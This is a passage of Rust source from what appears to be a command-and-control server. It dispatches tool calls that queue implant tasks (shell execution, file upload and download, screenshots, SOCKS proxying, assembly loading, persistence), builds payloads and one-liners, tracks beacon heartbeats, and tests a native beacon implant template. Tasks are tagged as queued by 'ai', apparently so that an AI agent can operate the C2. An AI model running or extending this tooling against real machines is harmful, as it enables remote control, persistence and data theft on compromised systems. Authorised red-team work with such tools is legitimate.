                        query.insert(key.to_owned(), value);
                    }
                }
                return list_tasks(State(state_for_call), authenticated, Query(query))
                    .await
                    .map(|response| response.0);
            }
            require_tool_permission(&authenticated.0, "c2:write")?;
            let session_id = required(arguments, "session_id")?;
            authorize_session_row(state, &authenticated, &session_id).await?;
            if arguments.get("task_type").is_none()
                && arguments
                    .get("payload")
                    .and_then(|payload| payload.get("task_type"))
                    .is_none()
            {
                return Err(ApiError::BadRequest("task_type is required".into()));
            }
            let merged = merge_nested_payload(arguments);
            let task_type = stripped_string(&merged, "task_type");
            const SUPPORTED_TASK_TYPES: &[&str] = &[
                "exec",
                "shell",
                "pwd",
                "cd",
                "ls",
                "ps",
                "kill_proc",
                "upload",
                "download",
                "screenshot",
                "port_fwd",
                "socks_start",
                "socks_stop",
                "load_assembly",
                "persist",
                "sleep",
                "exit",
            ];
            if !SUPPORTED_TASK_TYPES.contains(&task_type.as_str()) {
                return Err(ApiError::BadRequest(format!(
                    "unsupported task_type: {task_type}"
                )));
            }
            let mut task_payload = json!({});
            for key in [
                "command",
                "path",
                "pid",
                "remote_path",
                "file_id",
                "data",
                "args",
                "action",
                "local_port",
                "remote_host",
                "remote_port",
                "port",
                "method",
                "timeout_seconds",
            ] {
                if let Some(value) = merged.get(key)
                    && !value.is_null()
                {
                    task_payload[key] = value.clone();
                }
            }
            let task_id = enqueue_task_row(
                state,
                &session_id,
                &task_type,
                task_payload,
                "ai",
                (!conversation_id.is_empty()).then(|| conversation_id.to_owned()),
            )
            .await?;
            emit_event(
                state,
                "info",
                "task",
                Some(&session_id),
                Some(&task_id),
                "task queued",
                json!({"task_type": task_type}),
            )
            .await;
            let row = task_row(state, &task_id).await?;
            Ok(json!({ "task": task_json(&row), "task_id": task_id }))
        }
        "c2_task_manage" => {
            let action = tool_action(arguments);
            match action.as_str() {
                "get_result" => {
                    require_tool_permission(&authenticated.0, "c2:read")?;
                    let id = required(arguments, "task_id")?;
                    get_task(State(state_for_call), authenticated, Path(id))
                        .await
                        .map(|response| response.0)
                }
                "wait" => {
                    require_tool_permission(&authenticated.0, "c2:read")?;
                    let id = required(arguments, "task_id")?;
                    let mut query = HashMap::new();
                    let timeout = arguments
                        .get("timeout_seconds")
                        .and_then(Value::as_i64)
                        .unwrap_or(60)
                        .clamp(1, 300);
                    query.insert("timeout".to_owned(), timeout.to_string());
                    wait_task(State(state_for_call), authenticated, Path(id), Query(query))
                        .await
                        .map(|response| response.0)
                }
                "list" => {
                    require_tool_permission(&authenticated.0, "c2:read")?;
                    let mut query = HashMap::new();
                    for key in ["session_id", "status", "limit"] {
                        let value = text(arguments, key);
                        if !value.is_empty() {
                            query.insert(key.to_owned(), value);
                        }
                    }
                    list_tasks(State(state_for_call), authenticated, Query(query))
                        .await
                        .map(|response| response.0)
                }
                "cancel" => {
                    require_tool_permission(&authenticated.0, "c2:write")?;
                    let id = required(arguments, "task_id")?;
                    cancel_task(State(state_for_call), authenticated, Path(id))
                        .await
                        .map(|response| response.0)
                }
                other => Err(ApiError::BadRequest(format!(
                    "unknown c2_task_manage action: {other}"
                ))),
            }
        }
        "c2_payload" => {
            require_tool_permission(&authenticated.0, "c2:write")?;
            let action = tool_action(arguments);
            let merged = merge_nested_payload(arguments);
            match action.as_str() {
                "oneliner" => payload_oneliner(State(state_for_call), authenticated, Json(merged))
                    .await
                    .map(|response| response.0),
                "build" => payload_build(State(state_for_call), authenticated, Json(merged))
                    .await
                    .map(|response| response.0),
                other => Err(ApiError::BadRequest(format!(
                    "unknown c2_payload action: {other}"
                ))),
            }
        }
        "c2_event" => {
            let action = tool_action(arguments);
            match action.as_str() {
                "" | "list" | "query" => {
                    require_tool_permission(&authenticated.0, "c2:read")?;
                    let filtered = !text(arguments, "session_id").is_empty()
                        || !text(arguments, "task_id").is_empty();
                    if !filtered && authenticated.0.scope != "all" {
                        return Err(ApiError::Forbidden(
                            "unfiltered C2 event list requires global scope".into(),
                        ));
                    }
                    let mut query = HashMap::new();
                    for (source, target) in [
                        ("level", "level"),
                        ("category", "category"),
                        ("kind", "category"),
                        ("session_id", "session_id"),
                        ("task_id", "task_id"),
                        ("limit", "limit"),
                    ] {
                        let value = text(arguments, source);
                        if !value.is_empty() {
                            query.insert(target.to_owned(), value);
                        }
                    }
                    list_events(State(state_for_call), authenticated, Query(query))
                        .await
                        .map(|response| response.0)
                }
                "delete" => {
                    require_tool_permission(&authenticated.0, "c2:delete")?;
                    let ids = if let Some(ids) = arguments.get("ids").and_then(Value::as_array) {
                        ids.clone()
                    } else {
                        let mut query = HashMap::new();
                        for (source, target) in [
                            ("level", "level"),
                            ("category", "category"),
                            ("kind", "category"),
                            ("session_id", "session_id"),
                            ("task_id", "task_id"),
                        ] {
                            let value = text(arguments, source);
                            if !value.is_empty() {
                                query.insert(target.to_owned(), value);
                            }
                        }
                        if query.is_empty() {
                            return Err(ApiError::BadRequest(
                                "explicit event ids or at least one filter is required for delete"
                                    .into(),
                            ));
                        }
                        let Json(value) = list_events(
                            State(state_for_call.clone()),
                            authenticated.clone(),
                            Query(query),
                        )
                        .await?;
                        value["events"]
                            .as_array()
                            .map(|events| {
                                events
                                    .iter()
                                    .filter_map(|event| event["id"].as_str().map(str::to_owned))
                                    .map(Value::String)
                                    .collect::<Vec<_>>()
                            })
                            .unwrap_or_default()
                    };
                    if ids.is_empty() {
                        return Ok(json!({ "deleted": 0 }));
                    }
                    delete_events(
                        State(state_for_call),
                        authenticated,
                        Json(json!({ "ids": ids })),
                    )
                    .await
                    .map(|response| response.0)
                }
                other => Err(ApiError::BadRequest(format!(
                    "unknown c2_event action: {other}"
                ))),
            }
        }
        "c2_profile" => {
            let action = tool_action(arguments);
            match action.as_str() {
                "list" => {
                    require_tool_permission(&authenticated.0, "c2:read")?;
                    list_profiles(State(state_for_call), authenticated)
                        .await
                        .map(|response| response.0)
                }
                "get" => {
                    require_tool_permission(&authenticated.0, "c2:read")?;
                    let id = required(arguments, "profile_id")?;
                    get_profile(State(state_for_call), authenticated, Path(id))
                        .await
                        .map(|response| response.0)
                }
                "create" => {
                    require_tool_permission(&authenticated.0, "c2:write")?;
                    require_global_c2_scope(&authenticated.0, "c2:write")?;
                    let payload = merge_nested_payload(arguments);
                    create_profile(State(state_for_call), authenticated, Json(payload))
                        .await
                        .map(|response| response.0)
                }
                "update" => {
                    require_tool_permission(&authenticated.0, "c2:write")?;
                    require_global_c2_scope(&authenticated.0, "c2:write")?;
                    let id = required(arguments, "profile_id")?;
                    let payload = merge_nested_payload(arguments);
                    update_profile(
                        State(state_for_call),
                        authenticated,
                        Path(id),
                        Json(payload),
                    )
                    .await
                    .map(|response| response.0)
                }
                "delete" => {
                    require_tool_permission(&authenticated.0, "c2:delete")?;
                    require_global_c2_scope(&authenticated.0, "c2:delete")?;
                    let id = required(arguments, "profile_id")?;
                    delete_profile(State(state_for_call), authenticated, Path(id))
                        .await
                        .map(|response| response.0)
                }
                other => Err(ApiError::BadRequest(format!(
                    "unknown c2_profile action: {other}"
                ))),
            }
        }
        "c2_file" => {
            require_tool_permission(&authenticated.0, "c2:read")?;
            let action = tool_action(arguments);
            match action.as_str() {
                "list" => {
                    let session_id = required(arguments, "session_id")?;
                    authorize_session_row(state, &authenticated, &session_id).await?;
                    let mut query = HashMap::new();
                    query.insert("session_id".to_owned(), session_id);
                    let Json(value) =
                        list_files(State(state_for_call), authenticated, Query(query)).await?;
                    let task_filter = text(arguments, "task_id");
                    let files = value["files"]
                        .as_array()
                        .cloned()
                        .unwrap_or_default()
                        .into_iter()
                        .filter(|file| {
                            task_filter.is_empty()
                                || file["task_id"].as_str() == Some(task_filter.as_str())
                        })
                        .collect::<Vec<_>>();
                    Ok(json!({ "files": files, "count": files.len() }))
                }
                "get_result" => {
                    let task_id = required(arguments, "task_id")?;
                    let row = authorize_task_row(state, &authenticated, &task_id).await?;
                    let path = row
                        .try_get::<Option<String>, _>("result_blob_path")
                        .ok()
                        .flatten();
                    match path {
                        Some(path) => Ok(json!({
                            "has_file": true,
                            "task_id": task_id,
                            "file_path": path,
                            "size_bytes": tokio::fs::metadata(&path).await.ok().map(|meta| meta.len()),
                        })),
                        None => Ok(json!({ "has_file": false, "task_id": task_id })),
                    }
                }
                other => Err(ApiError::BadRequest(format!(
                    "unknown c2_file action: {other}"
                ))),
            }
        }
        _ => Err(ApiError::BadRequest(format!("unsupported c2 tool: {name}"))),
    }
}

fn stripped_string(value: &Value, key: &str) -> String {
    value
        .get(key)
        .and_then(Value::as_str)
        .map(str::trim)
        .filter(|value| !value.is_empty())
        .map(str::to_owned)
        .unwrap_or_default()
}

fn require_global_c2_scope(
    session: &crate::auth::Session,
    permission: &str,
) -> Result<(), ApiError> {
    let scope = session
        .permission_scopes
        .get(permission)
        .map(String::as_str)
        .unwrap_or(session.scope.as_str());
    if scope == "all" {
        Ok(())
    } else {
        Err(ApiError::Forbidden(format!(
            "C2 profile mutation requires global scope for {permission}"
        )))
    }
}

pub fn start_watchdog(state: AppState) {
    if state
        .c2_runtime
        .watchdog_active
        .swap(true, Ordering::SeqCst)
    {
        return;
    }
    tokio::spawn(async move {
        c2_watchdog_tick(&state).await;
        while state.c2_runtime.watchdog_active.load(Ordering::SeqCst) {
            tokio::time::sleep(Duration::from_secs(15)).await;
            if state.c2_runtime.watchdog_active.load(Ordering::SeqCst) {
                c2_watchdog_tick(&state).await;
            }
        }
    });
}

pub fn stop_watchdog(state: &AppState) {
    state
        .c2_runtime
        .watchdog_active
        .store(false, Ordering::SeqCst);
}

fn parse_c2_timestamp(value: &str) -> Option<chrono::DateTime<chrono::Utc>> {
    chrono::DateTime::parse_from_rfc3339(value)
        .ok()
        .map(|value| value.with_timezone(&chrono::Utc))
}

pub async fn c2_watchdog_tick(state: &AppState) {
    let now = chrono::Utc::now();
    let sessions = sqlx::query(
        "SELECT id, last_check_in, first_seen_at, sleep_seconds, jitter_percent FROM c2_sessions WHERE status IN ('active','sleeping')",
    )
    .fetch_all(state.db.pool())
    .await
    .unwrap_or_default();
    for session in sessions {
        let last_check_in = session.get::<String, _>("last_check_in");
        let last = parse_c2_timestamp(&last_check_in)
            .or_else(|| parse_c2_timestamp(&session.get::<String, _>("first_seen_at")));
        let Some(last) = last else {
            continue;
        };
        let sleep = session.get::<i64, _>("sleep_seconds");
        let jitter = session.get::<i64, _>("jitter_percent").clamp(0, 100) as f64;
        let expected_seconds = if sleep <= 0 {
            60.0
        } else {
            (sleep as f64 * (1.0 + jitter / 100.0) * 3.0).max(30.0)
        };
        let elapsed = now.signed_duration_since(last).num_milliseconds() as f64 / 1000.0;
        if elapsed <= expected_seconds {
            continue;
        }
        let session_id = session.get::<String, _>("id");
        let updated = sqlx::query(
            "UPDATE c2_sessions SET status = 'dead' WHERE id = ? AND status IN ('active','sleeping')",
        )
        .bind(&session_id)
        .execute(state.db.pool())
        .await
        .unwrap_or_default();
        if updated.rows_affected() > 0 {
            emit_event(
                state,
                "warning",
                "session",
                Some(&session_id),
                None,
                "session heartbeat timed out",
                json!({}),
            )
            .await;
        }
    }
    let tasks = sqlx::query(
        "SELECT t.id, t.session_id, t.sent_at, t.payload_json FROM c2_tasks t \
         JOIN c2_sessions s ON s.id = t.session_id \
         WHERE s.status = 'dead' AND t.status IN ('sent','running') \
           AND t.task_type IN ('exec','shell') AND t.sent_at IS NOT NULL",
    )
    .fetch_all(state.db.pool())
    .await
    .unwrap_or_default();
    for task in tasks {
        let Some(sent_at) = parse_c2_timestamp(&task.get::<String, _>("sent_at")) else {
            continue;
        };
        let payload: Value = serde_json::from_str(&task.get::<String, _>("payload_json"))
            .unwrap_or_else(|_| json!({}));
        let timeout_seconds = payload
            .get("timeout_seconds")
            .and_then(Value::as_f64)
            .filter(|value| *value > 0.0)
            .unwrap_or(60.0);
        if timeout_seconds > (i64::MAX as f64) / 1000.0 {
            continue;
        }
        let elapsed = now.signed_duration_since(sent_at).num_milliseconds() as f64 / 1000.0;
        if elapsed <= timeout_seconds + 30.0 {
            continue;
        }
        let task_id = task.get::<String, _>("id");
        let session_id = task.get::<String, _>("session_id");
        let updated = sqlx::query(
            "UPDATE c2_tasks SET status = 'failed', error = ?, completed_at = ? WHERE id = ? AND status IN ('sent','running')",
        )
        .bind("会话已离线且任务结果超过执行期限；远端进程是否终止尚未确认")
        .bind(sqlite_time_now())
        .bind(&task_id)
        .execute(state.db.pool())
        .await
        .unwrap_or_default();
        if updated.rows_affected() > 0 {
            emit_event(
                state,
                "warning",
                "task",
                Some(&session_id),
                Some(&task_id),
                "会话已离线且任务结果超过执行期限；远端进程是否终止尚未确认",
                json!({"timeout_seconds": timeout_seconds}),
            )
            .await;
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn native_target_mapping_covers_supported_platforms() {
        assert_eq!(
            native_target_triple("linux", "x86_64").unwrap(),
            "x86_64-unknown-linux-gnu"
        );
        assert_eq!(
            native_target_triple("windows", "amd64").unwrap(),
            "x86_64-pc-windows-gnu"
        );
        assert_eq!(
            native_target_triple("darwin", "arm64").unwrap(),
            "aarch64-apple-darwin"
        );
        assert!(native_target_triple("plan9", "x86_64").is_err());
    }

    #[test]
    fn native_beacon_template_renders_all_runtime_values() {
        let encryption_key = base64::engine::general_purpose::STANDARD.encode([0u8; 32]);
        let source = render_native_beacon(NativeBeaconConfig {
            endpoint: "http://127.0.0.1:8443/check_in",
            tasks_url: "http://127.0.0.1:8443/tasks",
            result_url: "http://127.0.0.1:8443/result",
            file_url: "http://127.0.0.1:8443/file/",
            ws_url: "",
            tcp_addr: "",
            transport: "http",
            transport_metadata: "http_beacon",
            token: "secret-token",
            encryption_key: &encryption_key,
            sleep_seconds: 5,
            jitter_percent: 25,
        });
        assert!(source.contains("const IMPLANT_TOKEN: &str = \"secret-token\";"));
        assert!(source.contains("const DEFAULT_SLEEP: u64 = 5;"));
        assert!(source.contains("const DEFAULT_JITTER: u64 = 25;"));
        assert!(!source.contains("__IMPLANT_TOKEN__"));
        assert!(!source.contains("__DEFAULT_SLEEP__"));
    }

    #[test]
    #[ignore = "invokes cargo to verify the generated native beacon source"]
    fn native_beacon_template_compiles_for_the_host() {
        let target_os = std::env::consts::OS;
        let target = native_target_triple(target_os, std::env::consts::ARCH).unwrap();
        let host = rustc_host_triple().unwrap();
        assert_eq!(target, host);
        let encryption_key = base64::engine::general_purpose::STANDARD.encode([0u8; 32]);
        let source = render_native_beacon(NativeBeaconConfig {
            endpoint: "http://127.0.0.1:8443/check_in",
            tasks_url: "http://127.0.0.1:8443/tasks",
            result_url: "http://127.0.0.1:8443/result",
            file_url: "http://127.0.0.1:8443/file/",
            ws_url: "",
            tcp_addr: "",
            transport: "http",
            transport_metadata: "http_beacon",
            token: "test-token",
            encryption_key: &encryption_key,
            sleep_seconds: 5,
            jitter_percent: 0,
        });
        let directory = tempfile::tempdir().unwrap();
        let bytes =
            build_native_beacon(&source, target_os, target, directory.path(), "test").unwrap();
        assert!(!bytes.is_empty());
    }
}
